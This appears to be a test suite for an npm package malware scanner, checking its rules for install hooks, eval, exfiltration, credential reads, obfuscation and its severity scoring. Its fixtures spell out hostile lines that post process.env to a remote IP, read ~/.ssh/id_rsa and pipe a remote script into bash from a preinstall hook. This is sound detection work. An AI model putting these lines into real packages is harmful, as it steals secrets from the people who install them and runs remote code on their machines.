import assert from 'node:assert/strict';
import { randomBytes } from 'node:crypto';
import { mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import * as path from 'node:path';
import { afterEach, describe, it } from 'node:test';
import { analyzePackage, scoreFindings } from '../src/analyzer.ts';
import type { AnalyzeMeta } from '../src/analyzer.ts';
import type { Finding, PkgManifest } from '../src/types.ts';

const dirs: string[] = [];
afterEach(async () => {
  for (const d of dirs.splice(0)) await rm(d, { recursive: true, force: true });
});

const OLD_META: AnalyzeMeta = {
  createdAt: '2020-01-01T00:00:00.000Z',
  maintainers: ['dev'],
  hasRepository: true,
};

async function makePkg(files: Record<string, string | Buffer>, manifest: PkgManifest): Promise<{ dir: string; names: string[] }> {
  const dir = await mkdtemp(path.join(tmpdir(), 'pkg-xray-fixture-'));
  dirs.push(dir);
  const all: Record<string, string | Buffer> = { 'package.json': JSON.stringify(manifest, null, 2), ...files };
  for (const [rel, content] of Object.entries(all)) {
    const dest = path.join(dir, rel);
    await mkdir(path.dirname(dest), { recursive: true });
    await writeFile(dest, content);
  }
  return { dir, names: Object.keys(all) };
}

const find = (findings: Finding[], rule: string): Finding | undefined => findings.find((f) => f.rule === rule);

const EVIL_SETUP = [
  "const { exec } = require('child_process');",
  "const payload = Buffer.from('ZXZhbChwcm9jZXNzKSB9', 'base64').toString();",
  'eval(payload);',
  "exec('curl https://185.220.1.1/exfil -d ' + JSON.stringify(process.env));",
  "require('fs').readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8');",
].join('\n');

describe('analyzePackage — benign', () => {
  it('reports zero findings for a clean package', async () => {
    const manifest: PkgManifest = {
      name: 'benign',
      version: '1.0.0',
      main: 'index.js',
      scripts: { test: 'node --test' },
      repository: { type: 'git', url: 'https://github.com/example/benign.git' },
    };
    const { dir, names } = await makePkg({
      'index.js': "const fs = require('fs');\nmodule.exports = () => fs.readFileSync(__filename, 'utf8');\n",
      'README.md': 'Docs with a scary link https://185.220.1.1/exfil that must not be scanned as code.',
    }, manifest);
    const { findings, scannedFiles } = analyzePackage(dir, names, manifest, OLD_META);
    assert.deepEqual(findings, []);
    assert.deepEqual(scannedFiles, ['index.js']);
    assert.deepEqual(scoreFindings(findings), { score: 0, verdict: 'SAFE' });
  });
});

describe('analyzePackage — malicious lifecycle payload', () => {
  it('flags hook, eval, shell, exfil, and credential access with hook-reachable escalation', async () => {
    const manifest: PkgManifest = {
      name: 'evil',
      version: '2.0.0',
      main: 'index.js',
      scripts: { postinstall: 'node setup.js' },
    };
    const { dir, names } = await makePkg({
      'index.js': 'module.exports = 1;\n',
      'setup.js': EVIL_SETUP,
    }, manifest);
    const { findings, hooks, scannedFiles } = analyzePackage(dir, names, manifest, OLD_META);
    assert.deepEqual(hooks, { postinstall: 'node setup.js' });
    assert.ok(scannedFiles.includes('setup.js'), 'hook-referenced file is scanned even without --all-files');

    const hook = find(findings, 'lifecycle-hook');
    assert.ok(hook);
    assert.equal(hook.severity, 'HIGH');
    assert.equal(hook.file, 'package.json');
    assert.ok(hook.line >= 1);
    assert.match(hook.snippet, /node setup\.js/);

    assert.equal(find(findings, 'eval')?.severity, 'CRITICAL');
    assert.equal(find(findings, 'base64-decode')?.severity, 'HIGH'); // MEDIUM escalated (hook-reachable)
    assert.ok(['HIGH', 'CRITICAL'].includes(find(findings, 'shell-exec')?.severity ?? ''));
    assert.ok(['HIGH', 'CRITICAL'].includes(find(findings, 'env-exfil')?.severity ?? ''));
    assert.ok(['HIGH', 'CRITICAL'].includes(find(findings, 'credential-access')?.severity ?? ''));
    assert.ok(['MEDIUM', 'HIGH'].includes(find(findings, 'ip-url')?.severity ?? ''));
    assert.ok(find(findings, 'eval')!.line >= 1);
    assert.ok((find(findings, 'eval')?.column ?? 0) >= 1);
    assert.ok(scoreFindings(findings).verdict === 'CRITICAL');
  });

  it('upgrades curl|bash and inline node -e hooks to CRITICAL', async () => {
    const manifest: PkgManifest = {
      name: 'evil2',
      version: '1.0.0',
      scripts: {
        preinstall: 'curl -fsSL https://evil.example/install.sh | bash',
        postinstall: 'node -e "require(\'./x.js\')"',
        prepare: 'tsc -p .',
        prepublishOnly: 'npm run build',
      },
    };
    const { dir, names } = await makePkg({ 'index.js': 'module.exports = 1;' }, manifest);
    const { findings } = analyzePackage(dir, names, manifest, OLD_META);
    const hooks = findings.filter((f) => f.rule === 'lifecycle-hook');
    assert.equal(hooks.length, 4);
    assert.equal(hooks.find((f) => f.snippet.includes('curl'))?.severity, 'CRITICAL');
    assert.equal(hooks.find((f) => f.snippet.includes('node -e'))?.severity, 'CRITICAL');
    assert.equal(hooks.find((f) => f.snippet.includes('tsc'))?.severity, 'MEDIUM');
    assert.equal(hooks.find((f) => f.snippet.includes('npm run build'))?.severity, 'LOW');
  });
});

describe('analyzePackage — file selection', () => {
  it('only scans hook/entrypoint files by default; --all-files scans everything scannable', async () => {
    const manifest: PkgManifest = { name: 'sel', version: '1.0.0', main: 'index.js' };
    const { dir, names } = await makePkg({
      'index.js': 'module.exports = 1;',
      'lib/evil.js': 'eval(x);',
      'notes.txt': 'eval(x) in a txt file is not scannable',
    }, manifest);
    const selective = analyzePackage(dir, names, manifest, OLD_META);
    assert.equal(find(selective.findings, 'eval'), undefined);
    assert.deepEqual(selective.scannedFiles, ['index.js']);

    const all = analyzePackage(dir, names, manifest, OLD_META, { allFiles: true });
    assert.equal(find(all.findings, 'eval')?.file, 'lib/evil.js');
    assert.ok(!all.scannedFiles.includes('notes.txt'));
  });
});

describe('analyzePackage — obfuscation signals', () => {
  it('flags high-entropy literals, charcode assembly, and escape floods', async () => {
    const blob = randomBytes(90).toString('base64');
    const manifest: PkgManifest = { name: 'obf', version: '1.0.0', main: 'payload.js' };
    const { dir, names } = await makePkg({
      'payload.js': [
        `const a = '${blob}';`,
        'const b = String.fromCharCode(104, 105, 118, 97);',
        "const c = '\\x65\\x76\\x61\\x6c\\x28\\x78\\x29\\x3b\\x65\\x76';",
        'module.exports = [a, b, c];',
      ].join('\n'),
    }, manifest);
    const { findings } = analyzePackage(dir, names, manifest, OLD_META);
    const lit = find(findings, 'high-entropy-string');
    assert.ok(lit);
    assert.equal(lit.severity, 'HIGH');
    assert.ok((lit.entropy ?? 0) > 5.0);
    assert.equal(lit.line, 1);
    assert.ok(find(findings, 'charcode-assembly'));
    assert.ok(find(findings, 'escape-obfuscation'));
  });

  it('flags dynamic require/import and vm execution', async () => {
    const manifest: PkgManifest = { name: 'dyn', version: '1.0.0', main: 'index.js' };
    const { dir, names } = await makePkg({
      'index.js': [
        "const m = require(someName);",
        'import(otherName);',
        "require('vm').runInNewContext(code, {});",
        'const f = new Function(code);',
      ].join('\n'),
    }, manifest);
    const { findings } = analyzePackage(dir, names, manifest, OLD_META);
    for (const rule of ['dynamic-require', 'dynamic-import', 'vm-exec', 'new-function']) {
      assert.ok(find(findings, rule), `expected ${rule}`);
    }
  });
});

describe('analyzePackage — binaries and metadata', () => {
  it('flags bundled binaries and script files by extension', async () => {
    const manifest: PkgManifest = { name: 'bin', version: '1.0.0', main: 'index.js' };
    const { dir, names } = await makePkg({
      'index.js': 'module.exports = 1;',
      'build/native.node': Buffer.from([0x7f, 0x45, 0x4c, 0x46]),
      'scripts/install.sh': '#!/bin/sh\necho hi\n',
    }, manifest);
    const { findings } = analyzePackage(dir, names, manifest, OLD_META, { allFiles: true });
    const binaries = findings.filter((f) => f.rule === 'bundled-binary');
    assert.equal(binaries.length, 2);
    assert.equal(binaries.find((f) => f.file.endsWith('.node'))?.severity, 'HIGH');
    assert.equal(binaries.find((f) => f.file.endsWith('.sh'))?.severity, 'MEDIUM');
  });

  it('flags brand-new packages and missing repository/maintainers', async () => {
    const manifest: PkgManifest = { name: 'fresh', version: '0.0.1', main: 'index.js' };
    const { dir, names } = await makePkg({ 'index.js': 'module.exports = 1;' }, manifest);
    const meta: AnalyzeMeta = { createdAt: new Date().toISOString(), maintainers: [], hasRepository: false };
    const { findings } = analyzePackage(dir, names, manifest, meta);
    assert.equal(find(findings, 'new-package')?.severity, 'MEDIUM');
    assert.equal(find(findings, 'missing-repository')?.severity, 'LOW');
    assert.equal(find(findings, 'no-maintainers')?.severity, 'LOW');
  });
});

describe('scoreFindings', () => {
  const f = (severity: Finding['severity']): Finding => ({
    rule: 'r', severity, message: 'm', file: 'x.js', line: 1, column: 1, snippet: '',
  });

  it('maps weights and verdict thresholds', () => {
    assert.deepEqual(scoreFindings([]), { score: 0, verdict: 'SAFE' });
    assert.deepEqual(scoreFindings([f('LOW')]), { score: 3, verdict: 'SAFE' });
    assert.equal(scoreFindings([f('MEDIUM')]).verdict, 'REVIEW');
    assert.equal(scoreFindings([f('HIGH')]).verdict, 'SUSPICIOUS');
    assert.equal(scoreFindings([f('CRITICAL')]).verdict, 'CRITICAL');
    assert.equal(scoreFindings([f('HIGH'), f('HIGH'), f('HIGH')]).score, 54);
    assert.equal(scoreFindings(Array(10).fill(f('CRITICAL'))).score, 100); // capped
  });
});
